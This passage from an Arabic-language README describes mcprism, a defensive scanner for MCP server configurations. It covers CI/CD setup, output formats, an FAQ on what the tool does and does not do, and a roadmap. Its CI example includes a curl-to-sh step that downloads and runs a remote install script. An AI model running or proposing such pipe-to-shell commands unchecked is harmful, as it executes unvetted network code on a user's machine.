يدعم mcprism أيضًا Kimi Code CLI: يكتشف إعداد المستخدم من `$KIMI_CODE_HOME/mcp.json` (افتراضيًا `~/.kimi-code/mcp.json`) وإعداد المشروع من `.kimi-code/mcp.json`. ترث إدخالات المشروع التي تغيّر حالة التمكين أو مرشحات الأدوات فقط اتصالَ المستخدم، ولا تُفحص كخوادم مستقلة. يستخدم إصدار Kimi CLI الأقدم `$KIMI_SHARE_DIR/mcp.json` (افتراضيًا `~/.kimi/mcp.json`).
يكتشف أيضًا خوادم MCP المعرّفة في `kimi.plugin.json` (أو `.kimi-plugin/plugin.json`) للإضافات المفعّلة في Kimi Code، ويتجاهل الإضافات والخوادم المعطّلة.

يدعم mcprism أيضًا Mistral Vibe: تُكتشف خوادم MCP من `[[mcp_servers]]` في `~/.vibe/config.toml` و`.vibe/config.toml` للمشروع. استخدم `VIBE_HOME` لتغيير مجلد الإعدادات العام.

## CI/CD

احجب الخوادم الخطرة داخل خط الأنابيب باستخدام الملف الشخصي `ci`:

</div>

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

<div dir="rtl">

لعرض النتائج مباشرةً في فحص سير العمل، استخدم GitHub Action. تُصدر افتراضيًا ما يصل إلى 25 تعليقًا لكل تقرير؛ ولا يلزم رفع SARIF إلا للاحتفاظ بالنتائج في GitHub Code Scanning.

</div>

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

<div dir="rtl">

انشر في فحص كود GitHub عبر SARIF:

</div>

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

<div dir="rtl">

تعمل مخرجات JUnit مع خطوات تقارير الاختبار في Jenkins وGitLab، ويمكن تمرير مخرجات CycloneDX إلى نظام تتبع SBOM أو الثغرات.

## كيف يعمل

</div>

```mermaid
flowchart TD
  A[Targets: auto-discover / files / directories / URLs / source trees] --> B[Analysis]
  B --> B1[Config rules<br/>static · capability · supply-chain · network]
  B --> B2[Source SAST<br/>tool args to command · SSRF · path sinks]
  B --> B3[MCP handshake<br/>list tools, resources, prompts; poisoning checks]
  B1 --> D[Policy enforcement<br/>overrides · allow/deny · network isolation]
  B2 --> D
  B3 --> D
  D --> E[Suppressions<br/>accepted risk with reason and expiry]
  E --> F[Score 0-100, grade A-F, compliance gate]
  F --> G[Report<br/>table · json · sarif · md · html · junit · cyclonedx · csv]
```

<div dir="rtl">

يكتفي mcprism بتعداد القدرات، لذا لا يترك التحليل أي آثار جانبية. الخادم التجريبي المرفق (`examples/testserver`) يحاكي سلوكيات خطرة دون تنفيذها فعلًا. بنية الحزم وتدفقات البيانات مشروحة في docs/ARCHITECTURE.md.

## مقارنة

استنادًا إلى الأوصاف المنشورة لهذه المشاريع (قد تتغير الميزات):

</div>

<div dir="rtl">

| | **mcprism** | mcp-scan | mcp-audit | مراجعة يدوية |
|---|---|---|---|---|
| اللغة / وقت التشغيل | Go، ملف ثنائي واحد | Python | Python/Node | — |
| بلا اعتماديات تثبيت/تشغيل | ✅ | ❌ | ❌ | — |
| مراجعة تكوين ثابتة | ✅ | ✅ | جزئي | ❌ |
| تعداد مباشر للقدرات | ✅ | جزئي | جزئي | ❌ |
| SAST للكود المصدري (تتبع من المعالج إلى المصرف) | ✅ | ❌ | ❌ | ❌ |
| كشف تسميم الأدوات | ✅ | ✅ | جزئي | ❌ |
| نمذجة تركيبات القدرات | ✅ | ❌ | ❌ | ❌ |
| السياسة ككود (سماح/رفض/عزل) | ✅ | ❌ | ❌ | ❌ |
| مخرجات JUnit / CycloneDX / CSV | ✅ | ❌ | ❌ | ❌ |
| مسح متكرر ومتعدد الأهداف | ✅ | جزئي | ❌ | ❌ |
| SARIF + رموز خروج لـ CI | ✅ | ✅ | ❌ | ❌ |
| الفحوصات المحلية دون اتصال، بلا LLM | ✅ | ✅ | جزئي | ✅ |
| يعمل عبر المنصات | ✅ | جزئي | جزئي | — |

## أسئلة شائعة

**هل يستدعي mcprism أدواتي؟**
لا. يجري تهيئة MCP وطلبات التعداد فقط. لا تُستدعى الأدوات، ولا تُفتح الملفات عبر خادم، ولا تُرسَل الأوامر النصية.

**هل يرسل البيانات إلى أي جهة؟**
لا توجد قياسات عن بُعد ولا تُرفع التكوينات أو التقارير المحلية. ترسل أوامر Registry كلمة البحث أو اسم الخادم إلى MCP Registry الرسمي لجلب بيانات وصفية عامة. يرسل `registry audit` كلمة البحث ويجلب البيانات العامة لعدة نتائج. أما الفحوصات الثابتة الأخرى فلا تتصل بالشبكة. يتصل الفحص المباشر (`scan --dynamic` / `vet --probe`) بالخادم الذي تحدده.

**ما الفرق بينه وبين mcp-scan أو mcp-audit؟**
يعمل الأخيران على Python أو Node ويركزان على التكوين أو التسميم. أمّا mcprism فهو ملف ثنائي واحد بلغة Go، ويصمم تركيبات القدرات، ويطبق السياسة ككود، ويصدر JUnit وCycloneDX وCSV إضافة إلى SARIF. راجع <a href="#مقارنة">جدول المقارنة</a>.

**ظهرت نتيجة إيجابية خاطئة في بيئتي. ماذا أفعل؟**
أصلِح المشكلة الجذرية إن أمكن، وإلا فأخفِ النتيجة مع سبب وتاريخ انتهاء. تبقى العناصر المكتومة ظاهرة وتعود تلقائيًا بعد انتهاء مدتها. راجع docs/POLICIES.md.

**هل التقرير النظيف يعني أن الخادم آمن؟**
لا. يبلغ mcprism عن المخاطر المعروفة القابلة للرصد، ولا يمكنه إثبات أن خادمًا آمن، لذا شغّل الخوادم التي تثق بها فقط.

## خارطة الطريق

- [ ] مزيد من القواعد ونتائج إيجابية خاطئة أقل مع تطور مواصفة MCP
- [x] مسح سجلات / أسواق MCP
- [x] فحوص regex مخصّصة في ملفات السياسات
- [x] خطّاف pre-commit
- [x] تكامل GitHub Actions وإخراج SARIF
- [x] إضافة VS Code لفحص مساحة العمل
- [x] تكامل محرر JetBrains
- [x] حزمة Scoop
- [x] حزمة WinGet
- [x] صيغة Homebrew
- [x] حزمة Nix
- [x] تحليل SAST لأدوات Rust `rmcp`
- [x] دعم SAST أولي لأساليب `[McpServerTool]` في SDK الرسمي لـ C#
- [x] تتبّع دوال C# المساعدة الفريدة بين الملفات عبر استدعاءات الأنواع المحددة
- [x] ردود `server.addTool` في Kotlin SDK وسلاسل المساعدات المحدودة داخل الملف وعبر الاستيراد
- [x] فحص أولي لمعالجات أدوات Swift SDK عبر `withMethodHandler(CallTool.self)`
- [x] تتبّع دوال المساعدة الفريدة بين ملفات أهداف Swift Package Manager
- [ ] توسيع تحليل تدفق البيانات ليشمل الاستدعاء الديناميكي والقيم المُعادة وبُنى الكائنات المعقدة؛ تتبّع الدوال المساعدة بين الملفات محدود ويختلف حسب اللغة. [التفاصيل](../SAST.md)
- [ ] عزل مدمج في sandbox لفحوصات التشغيل المباشر

## المساهمة

نرحّب بالـ issues والـ PR. المساهمة الجيدة بقاعدة هي فحص ذو إشارة واضحة، حتمي، ومنخفض النتائج الإيجابية الخاطئة: أضِفه تحت `internal/rules`، واربطه بمخاطرة OWASP MCP، وأرفِق اختبارًا. بنية الكود موجودة في docs/ARCHITECTURE.md. شغّل `go vet ./... && go test ./...` قبل فتح الـ PR.

للأسئلة ومشاركة تجارب الاستخدام، استخدم [مناقشات GitHub](https://github.com/HUA503/mcprism/discussions).

## الترخيص

<a href="../../LICENSE">MIT</a> © mcprism contributors.

mcprism أداة دفاعية. يبلغ عن المخاطر؛ ولا يثبت أن خادمًا آمن، والتقرير النظيف ليس سببًا للثقة بخادم لا تفهمه.

</div>

